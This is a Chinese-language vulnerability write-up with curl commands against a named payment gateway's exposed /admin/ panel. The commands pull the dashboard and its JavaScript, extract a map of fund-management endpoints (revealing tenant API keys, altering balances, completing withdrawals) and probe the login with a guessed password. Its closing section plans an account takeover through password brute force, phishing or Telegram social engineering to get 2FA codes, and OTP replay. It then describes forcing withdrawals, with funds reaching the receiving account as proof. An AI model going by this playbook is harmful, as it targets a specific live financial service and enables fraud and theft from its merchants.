# JansPay 超管后台 /admin/ 未鉴权暴露（Portal Owner dashboard + 全量管理 API 面）

## 一、前置条件
- 能出网直连目标 HTTPS，带普通浏览器 UA（Chrome/131），无需任何 Cookie / Token / API-Key。
- 代理/DNS 被 fake-ip 劫持时加 --noproxy '*'（或 dns.google 解析真实 IP 后 --resolve 钉住）；否则可能拿到 SPA 外壳或 502。
- 该漏洞仅证明「后台前端 + 管理接口清单可匿名获取」，管理 API 写面本身需「管理员口令 + Telegram 2FA OTP」，单靠本漏洞不能下发资金。

## 二、请求 / 命令

```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

# 1) 后台前端无认证暴露
curl -sS --noproxy '*' -A "$UA" -o admin.html -w '%{http_code} %{size_download}\n' https://janspayment.com/admin/
grep -o '<title>[^<]*</title>' admin.html
# 判据：200 且 size ≈ 99xxx，title = "Portal Owner · Payment Gateway Dashboard"

# 2) 抓 app.js 提取全量管理 API 地图
curl -sS --noproxy '*' -A "$UA" -o app.js https://janspayment.com/admin/app.js?v=26
grep -nE "api\(['\`\"]/" app.js | head -100
# 关键端点（命中即成立）：
#   api('/tenants?reveal=1')                        -> 明文查看全部租户 API Key
#   api(`/tenants/${id}/balance`)                   -> 改租户余额
#   api(`/tenants/${id}/regenerate`)                -> 重置租户 API Key
#   api(`/withdrawals/${id}/complete`)              -> 直接确认出款
#   api(`/withdrawals/${id}/reject`)                -> 驳回出款
#   api('/backup/restore') / api('/backup/') / api('/backups/delete')  -> 数据库备份下载/恢复/删除
#   api('/pg-settings')  api('/cluster/status')  api('/broadcast')

# 3) 负控：证明写面有鉴权、暴露≠可达
for p in tenants withdrawals pg-settings; do
  printf '%s -> ' "$p"; curl -sS --noproxy '*' -A "$UA" -o - -w ' [%{http_code}]\n' "https://janspayment.com/admin/api/$p"
done
# 判据：全部 401 {"success":false,"message":"Unauthorized: login admin dulu"}

# 4) 登录面画像
curl -sS --noproxy '*' -A "$UA" -H 'Content-Type: application/json' \
  -d '{"password":"admin"}' https://janspayment.com/admin/api/login
# 判据：401 {"message":"Password salah"}；说明口令正确后仍需 2FA（temp_token → POST /admin/api/login-verify-otp）
```

## 三、判据（四条同时成立才认定）
1. GET /admin/ 无任何 Cookie/Token → 200，约 99KB，title 为 "Portal Owner · Payment Gateway Dashboard"。
2. GET /admin/app.js 可下载，含上表全部 /admin/api/* 资金与租户管理端点，特别是 tenants?reveal=1 / withdrawals/{id}/complete / tenants/{id}/balance / backup/restore。
3. 未认证直接调 /admin/api/* → 401 "login admin dulu"（证明当前只是暴露面，写面不可直接调用）。
4. /admin/api/login 有口令校验且登录后需 2FA OTP（存在 /admin/api/login-verify-otp）。

## 四、失败时的常见原因
- 返回 HTML SPA 外壳而非 API/JS：DNS 被 fake-ip 劫持或走代理被前置拦截 → 加 --noproxy '*' 或 --resolve 钉源站 IP。
- 空 UA 被 WAF 挡 → 必须带浏览器 UA。
- /admin/app.js 404 → 版本号参数变化，先从 /admin/ HTML 的 <script src> 取真实 app.js 路径与 ?v=。
- 若 /admin/api/* 也返回 200：说明超管鉴权整体缺失，属更严重问题，应立即评估能否执行 withdrawals/{id}/complete 等写操作（务必先取得授权，且只用自建测试出款单验证）。

## 五、利用价值与后续方向
- 本漏洞给的是「超管后台入口 + 全量敏感资金接口清单」。真正的资金下发需先攻破登录层：
  · 口令爆破/弱口令（注意可能限速锁定）；
  · 2FA 绕过或 OTP 泄露（钓鱼、Telegram bot 社工、OTP 重放/无绑定）；
  · 若发现某版本 2FA 未强制启用，口令正确即接管 → 直接 POST /admin/api/withdrawals/{id}/complete 确认出款、GET /admin/api/tenants?reveal=1 批量拿各商户 Key。
- 拿到超管会话后，资金落地证据应为：提现单状态变为 completed/已下发 + 目标收款账户实际到账（以到账为准，接口返回成功不算）。